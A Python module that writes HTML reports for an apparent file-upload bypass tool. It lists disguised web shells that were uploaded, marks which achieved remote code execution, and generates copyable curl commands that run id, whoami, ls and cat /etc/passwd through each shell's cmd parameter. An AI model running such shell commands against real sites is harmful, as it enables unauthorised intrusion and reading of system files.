"""
HTML Report Generator - Generate beautiful HTML report
"""

import datetime
import html

class ReportGenerator:
    def __init__(self, config):
        self.config = config
        self.timestamp = datetime.datetime.now()
    
    def generate(self, results, output_file="report.html"):
        """Generate HTML report dari hasil bypass."""
        html_content = self._generate_html(results)
        
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                f.write(html_content)
            return True
        except Exception as e:
            print(f"[!] Error saving report: {str(e)}")
            return False
    
    def _generate_html(self, results):
        """Generate full HTML content."""
        css = self._get_css()
        header = self._generate_header()
        summary = self._generate_summary(results)
        success_table = self._generate_success_table(results.get('successful', []))
        commands = self._generate_commands(results.get('entry_points', []))
        failed_section = self._generate_failed_section(results.get('failed', []))
        config_section = self._generate_config_section()
        
        html_template = f"""<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Bypass Upload Report - {html.escape(self.config.get('url') or 'N/A')}</title>
    <style>{css}</style>
</head>
<body>
    {header}
    {summary}
    {success_table}
    {commands}
    {failed_section}
    {config_section}
    
    <script>{self._get_javascript()}</script>
</body>
</html>"""
        
        return html_template
    
    def _generate_header(self):
        return f"""
    <div class="header">
        <h1>🎯 Bypass Upload Report</h1>
        <p class="timestamp">Generated: {self.timestamp.strftime('%d %B %Y, %H:%M:%S')}</p>
    </div>
"""
    
    def _generate_summary(self, results):
        total = results.get('total_attempts', 0)
        success = results.get('success_count', 0)
        failed = results.get('fail_count', 0)
        rce = results.get('rce_count', 0)
        duration = results.get('duration', 'N/A')
        requests = results.get('http_requests', 0)
        
        return f"""
    <div class="summary">
        <h2>📊 Ringkasan</h2>
        <table>
            <tr><td><strong>Target URL</strong></td><td>{html.escape(self.config.get('url') or 'N/A')}</td></tr>
            <tr><td><strong>Tanggal</strong></td><td>{self.timestamp.strftime('%d/%m/%Y %H:%M:%S')}</td></tr>
            <tr><td><strong>Total Percobaan</strong></td><td>{total}</td></tr>
            <tr><td><strong>Berhasil Upload</strong></td><td class="success">{success}</td></tr>
            <tr><td><strong>Gagal Upload</strong></td><td class="fail">{failed}</td></tr>
            <tr><td><strong>Code Execution</strong></td><td class="critical">{rce}</td></tr>
            <tr><td><strong>HTTP Requests</strong></td><td>{requests}</td></tr>
            <tr><td><strong>Durasi</strong></td><td>{duration}</td></tr>
        </table>
    </div>
"""
    
    def _generate_success_table(self, successful_uploads):
        if not successful_uploads:
            return """
    <div class="section">
        <h2>✅ Upload Berhasil</h2>
        <p class="no-data">Tidak ada upload yang berhasil.</p>
    </div>
"""
        
        rows = []
        for i, upload in enumerate(successful_uploads, 1):
            rce_status = '✓ RCE' if upload.get('code_exec') else '✗'
            rce_class = 'rce-yes' if upload.get('code_exec') else 'rce-no'
            
            # Pastikan url tidak None sebelum html.escape()
            safe_url = upload.get('url') or ''
            safe_filename = upload.get('filename') or 'N/A'
            safe_mime = upload.get('mime') or 'N/A'
            safe_template = upload.get('template') or 'N/A'
            
            url_link = f"<a href='{html.escape(safe_url)}' target='_blank'>{html.escape(safe_url or 'N/A')}</a>" if safe_url else 'N/A'
            
            rows.append(f"""
            <tr class="{rce_class}">
                <td>{i}</td>
                <td><code>{html.escape(safe_filename)}</code></td>
                <td>{html.escape(safe_mime)}</td>
                <td>{html.escape(safe_template)}</td>
                <td>{url_link}</td>
                <td class="rce-cell">{rce_status}</td>
                <td>
                    <button onclick="copyText('{html.escape(safe_url)}')">Copy URL</button>
                    <button onclick="copyText('curl {html.escape(safe_url)}?cmd=id')">Copy cURL</button>
                </td>
            </tr>
""")
        
        return f"""
    <div class="section">
        <h2>✅ Upload Berhasil ({len(successful_uploads)})</h2>
        <table class="results-table">
            <thead>
                <tr>
                    <th>No</th>
                    <th>Filename</th>
                    <th>MIME Type</th>
                    <th>Template</th>
                    <th>URL</th>
                    <th>RCE</th>
                    <th>Actions</th>
                </tr>
            </thead>
            <tbody>
                {''.join(rows)}
            </tbody>
        </table>
    </div>
"""
    
    def _generate_commands(self, entry_points):
        if not entry_points:
            return ""
        
        commands_list = []
        for i, entry in enumerate(entry_points, 1):
            url = entry.get('url', '')
            filename = entry.get('filename', '')
            commands_list.append(f"""
# Shell {i}: {filename}
curl '{url}?cmd=id'
curl '{url}?cmd=whoami'
curl '{url}?cmd=cat+/etc/passwd'
curl '{url}?cmd=ls+-la'
""")
        
        return f"""
    <div class="section commands">
        <h2>🔐 Shell Access Commands</h2>
        <pre><code>{''.join(commands_list)}</code></pre>
        <button onclick="copyText(document.querySelector('.commands code').textContent)">Copy All Commands</button>
    </div>
"""
    
    def _generate_failed_section(self, failed_uploads):
        if not failed_uploads or len(failed_uploads) == 0:
            return ""
        
        return f"""
    <div class="section collapsed-section">
        <h2 onclick="toggleSection(this)">❌ Upload Gagal ({len(failed_uploads)}) [Klik untuk expand] <span class="toggle">▼</span></h2>
        <div class="collapsible-content" style="display:none;">
            <p class="info">Menampilkan 50 percobaan pertama yang gagal...</p>
            <table class="results-table">
                <thead>
                    <tr>
                        <th>No</th>
                        <th>Filename</th>
                        <th>MIME Type</th>
                        <th>Reason</th>
                    </tr>
                </thead>
                <tbody>
                    {''.join([f"<tr><td>{i}</td><td><code>{html.escape(f.get('filename') or 'N/A')}</code></td><td>{html.escape(f.get('mime') or 'N/A')}</td><td>{html.escape(f.get('reason') or 'Unknown')}</td></tr>" for i, f in enumerate(failed_uploads[:50], 1)])}
                </tbody>
            </table>
        </div>
    </div>
"""
    
    def _generate_config_section(self):
        return f"""
    <div class="section config-section">
        <h2>⚙️ Konfigurasi yang Digunakan</h2>
        <table>
            <tr><td><strong>URL</strong></td><td>{html.escape(self.config.get('url') or 'N/A')}</td></tr>
            <tr><td><strong>Cookie</strong></td><td>{'Ya' if self.config.get('cookies') else 'Tidak'}</td></tr>
            <tr><td><strong>Field Input</strong></td><td>{html.escape(self.config.get('inputName') or 'N/A')}</td></tr>
            <tr><td><strong>POST Data</strong></td><td>{'Ya' if self.config.get('postData') else 'Tidak'}</td></tr>
            <tr><td><strong>Success Regex</strong></td><td>{html.escape(self.config.get('successRegex') or 'N/A')}</td></tr>
            <tr><td><strong>Upload Path</strong></td><td>{html.escape((self.config.get('uploadsPath') or 'Not set'))}</td></tr>
            <tr><td><strong>Threads</strong></td><td>{self.config.get('threads', 'N/A')}</td></tr>
            <tr><td><strong>Obfuscation Level</strong></td><td>{self.config.get('obfuscationLevel', 'N/A')}</td></tr>
            <tr><td><strong>Delay</strong></td><td>{self.config.get('delay', 0)}s</td></tr>
        </table>
    </div>
"""
    
    def _get_css(self):
        return """
* { margin: 0; padding: 0; box-sizing: border-box; }
body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #f5f5f5; padding: 20px; line-height: 1.6; }
.header { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 30px; border-radius: 10px; margin-bottom: 20px; text-align: center; box-shadow: 0 4px 6px rgba(0,0,0,0.1); }
.header h1 { font-size: 2.5em; margin-bottom: 10px; }
.timestamp { opacity: 0.9; font-size: 0.9em; }
.section { background: white; padding: 25px; margin-bottom: 20px; border-radius: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
.section h2 { color: #333; margin-bottom: 15px; font-size: 1.5em; border-bottom: 3px solid #667eea; padding-bottom: 10px; }
table { width: 100%; border-collapse: collapse; margin-top: 15px; }
table th, table td { padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }
table th { background: #667eea; color: white; font-weight: 600; }
table tr:hover { background: #f9f9f9; }
code { background: #f4f4f4; padding: 2px 6px; border-radius: 3px; font-family: 'Courier New', monospace; }
.success { color: #27ae60; font-weight: bold; }
.fail { color: #e74c3c; font-weight: bold; }
.critical { color: #f39c12; font-weight: bold; }
.rce-yes { background: #d5f4e6; }
.rce-no { background: #ffeaa7; }
.rce-cell { font-weight: bold; text-align: center; }
button { background: #667eea; color: white; border: none; padding: 8px 15px; border-radius: 5px; cursor: pointer; margin: 2px; font-size: 0.9em; transition: background 0.3s; }
button:hover { background: #764ba2; }
pre { background: #2d3436; color: #dfe6e9; padding: 20px; border-radius: 8px; overflow-x: auto; margin-top: 10px; }
pre code { background: transparent; color: #dfe6e9; padding: 0; }
.no-data { color: #7f8c8d; font-style: italic; padding: 20px; text-align: center; }
.collapsed-section h2 { cursor: pointer; user-select: none; }
.collapsed-section h2:hover { color: #667eea; }
.toggle { float: right; transition: transform 0.3s; }
.info { background: #e3f2fd; padding: 10px; border-radius: 5px; margin: 10px 0; color: #1976d2; }
a { color: #667eea; text-decoration: none; }
a:hover { text-decoration: underline; }
.commands { background: #f8f9fa; }
@media print { body { background: white; } .section { box-shadow: none; page-break-inside: avoid; } }
"""
    
    def _get_javascript(self):
        return """
function copyText(text) {
    navigator.clipboard.writeText(text).then(() => {
        alert('Copied to clipboard!');
    }).catch(err => {
        console.error('Copy failed:', err);
    });
}

function toggleSection(element) {
    const content = element.nextElementSibling;
    const toggle = element.querySelector('.toggle');
    if (content.style.display === 'none') {
        content.style.display = 'block';
        toggle.textContent = '▲';
    } else {
        content.style.display = 'none';
        toggle.textContent = '▼';
    }
}
"""

if __name__ == "__main__":
    # Test
    config = {
        'url': 'https://test.com/upload',
        'inputName': 'file',
        'cookies': {'session': 'abc'},
        'successRegex': 'success',
        'threads': 4
    }
    
    results = {
        'total_attempts': 100,
        'success_count': 5,
        'fail_count': 95,
        'rce_count': 2,
        'duration': '00:01:30',
        'http_requests': 105,
        'successful': [
            {'filename': 'test.php.jpg', 'mime': 'image/jpeg', 'template': 'phpinfo', 'code_exec': True, 'url': 'http://test.com/uploads/test.php.jpg'},
            {'filename': 'shell.phtml', 'mime': 'text/html', 'template': 'nastygif', 'code_exec': True, 'url': 'http://test.com/uploads/shell.phtml'},
        ],
        'entry_points': [
            {'filename': 'test.php.jpg', 'url': 'http://test.com/uploads/test.php.jpg'},
        ],
        'failed': []
    }
    
    gen = ReportGenerator(config)
    gen.generate(results, 'test_report.html')
    print("[+] Test report generated: test_report.html")
